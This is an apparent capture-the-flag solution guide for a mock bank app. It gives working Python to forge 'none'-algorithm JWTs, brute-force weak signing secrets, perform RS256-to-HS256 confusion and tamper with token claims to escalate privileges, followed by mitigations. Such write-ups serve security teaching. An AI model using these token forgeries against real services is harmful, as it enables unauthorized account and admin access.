# QuantumBank CTF Challenge - Solution Guide

## 🎯 Challenge Overview
This CTF challenge demonstrates multiple JWT vulnerabilities in a realistic banking application. Players must exploit various JWT weaknesses to gain admin access and steal the Golden Bitcoin Wallet.

## 🔓 Solution Walkthrough

### Step 1: Initial Reconnaissance
1. Start the server: `python quantum_bank.py`
2. Visit `http://localhost:8080`
3. Login with demo credentials: `alice` / `password123`
4. Notice the JWT token is displayed on the dashboard (poor security practice!)

### Step 2: JWT Token Analysis
The initial token looks like:
```
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhbGljZSIsImFkbWluIjpmYWxzZSwidXNlcl9pZCI6InVzcl8wMDEiLCJpYXQiOjE3MjQ1OTIwMDAsImV4cCI6MTcyNDU5NTYwMCwiYmFuayI6IlF1YW50dW1CYW5rIn0.signature
```

Decode the payload:
```json
{
  "sub": "alice",
  "admin": false,
  "user_id": "usr_001", 
  "iat": 1724592000,
  "exp": 1724595600,
  "bank": "QuantumBank"
}
```

### Step 3: Vulnerability 1 - None Algorithm Attack
The most straightforward attack is using the "none" algorithm:

1. **Modify the header** to use "none" algorithm:
```json
{"typ": "JWT", "alg": "none"}
```

2. **Modify the payload** to grant admin access:
```json
{
  "sub": "alice",
  "admin": true,
  "user_id": "usr_001",
  "iat": 1724592000,
  "exp": 1724595600,
  "bank": "QuantumBank"
}
```

3. **Create the unsigned token**:
```python
import base64
import json

header = {"typ": "JWT", "alg": "none"}
payload = {
    "sub": "alice",
    "admin": True,
    "user_id": "usr_001",
    "iat": 1724592000,
    "exp": 1724595600,
    "bank": "QuantumBank"
}

header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=')
payload_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().rstrip('=')

# Note the empty signature and trailing dot
none_token = f"{header_b64}.{payload_b64}."
```

### Step 4: Vulnerability 2 - Weak Secret Brute Force
If the none algorithm doesn't work, try brute forcing the secret:

```python
import jwt

# Common secrets to try (from the source code)
secrets = ['quantum', 'secret', 'password', 'admin2019', 'key', 'jwt']

token = "your_original_token_here"

for secret in secrets:
    try:
        payload = jwt.decode(token, secret, algorithms=["HS256"])
        print(f"Found secret: {secret}")
        # Now create admin token with this secret
        admin_payload = payload.copy()
        admin_payload['admin'] = True
        admin_token = jwt.encode(admin_payload, secret, algorithm="HS256")
        print(f"Admin token: {admin_token}")
        break
    except jwt.InvalidSignatureError:
        continue
```

### Step 5: Gaining Admin Access
Once you have an admin token (from either attack), you can:

1. Access `/admin/vault` endpoint
2. Access `/admin/users` endpoint  
3. Notice the `quantumbot` user with special properties

### Step 6: The Final Exploit - Golden Wallet Access
The key insight is that you need to become the `quantumbot` user to access the Golden Bitcoin Wallet:

```python
import jwt
import json
import base64

# Create token as quantumbot user
header = {"typ": "JWT", "alg": "none"}
quantum_payload = {
    "sub": "quantumbot",
    "admin": True,
    "user_id": "usr_quantum",
    "iat": 1724592000,
    "exp": 1724595600,
    "bank": "QuantumBank"
}

header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=')
payload_b64 = base64.urlsafe_b64encode(json.dumps(quantum_payload).encode()).decode().rstrip('=')

quantum_token = f"{header_b64}.{payload_b64}."
print(f"Quantum token: {quantum_token}")
```

### Step 7: Victory!
Use the `quantumbot` token to access `/admin/vault` and get the flag:

```
CTF{JWT_N0n3_4lg0r1thm_4nd_w34k_s3cr3t_pwn3d_qu4ntum_b4nk_2024}
```

## 🛠️ Alternative Attack Vectors

### Algorithm Confusion Attack (RS256 → HS256)
```python
# If the app uses RS256, you can sometimes force it to use HS256 with the public key
import jwt
from cryptography.hazmat.primitives import serialization

# Get the public key from the server (if exposed)
# Use it as HMAC secret for HS256
public_key_pem = "-----BEGIN PUBLIC KEY-----\n...\n-----END PUBLIC KEY-----"

# Create token using public key as HMAC secret
payload = {"sub": "admin", "admin": True}
malicious_token = jwt.encode(payload, public_key_pem, algorithm="HS256")
```

### Token Manipulation
```python
# Manually craft tokens by manipulating base64 encoded parts
import base64
import json

def decode_jwt_part(part):
    # Add padding if needed
    part += '=' * (4 - len(part) % 4)
    return json.loads(base64.urlsafe_b64decode(part))

def encode_jwt_part(data):
    return base64.urlsafe_b64encode(json.dumps(data).encode()).decode().rstrip('=')

# Split token and modify
parts = original_token.split('.')
payload = decode_jwt_part(parts[1])
payload['admin'] = True
payload['sub'] = 'quantumbot'
parts[1] = encode_jwt_part(payload)

# For none algorithm, empty the signature
if using_none_alg:
    parts[2] = ''

modified_token = '.'.join(parts)
```

## 🎓 Learning Objectives

This challenge teaches:

1. **None Algorithm Vulnerability**: JWT libraries that accept "none" algorithm without proper validation
2. **Weak Secrets**: Importance of using cryptographically secure secrets
3. **Algorithm Confusion**: How RS256 public keys can be used as HMAC secrets
4. **Token Manipulation**: Manual JWT crafting and payload modification
5. **Privilege Escalation**: Moving from regular user to admin to special user access

## 🔒 Security Lessons

### Vulnerabilities Demonstrated:
- Accepting "none" algorithm
- Weak/predictable secrets
- Algorithm confusion attacks
- Improper token validation
- Information disclosure (showing JWT tokens)
- Missing algorithm whitelist

### Proper Mitigations:
- Explicitly specify allowed algorithms
- Use strong, random secrets (>256 bits)
- Never accept "none" algorithm in production
- Implement proper token validation
- Use secure token storage (httpOnly cookies)
- Regular secret rotation
- Proper error handling without information leakage

## 🏆 Challenge Difficulty Progression

1. **Beginner**: None algorithm attack (most obvious)
2. **Intermediate**: Secret brute forcing 
3. **Advanced**: Algorithm confusion + user enumeration
4. **Expert**: Full chain exploitation to quantum wallet

This multi-layered approach ensures players of different skill levels can engage with the challenge while learning progressively more advanced JWT attack techniques.
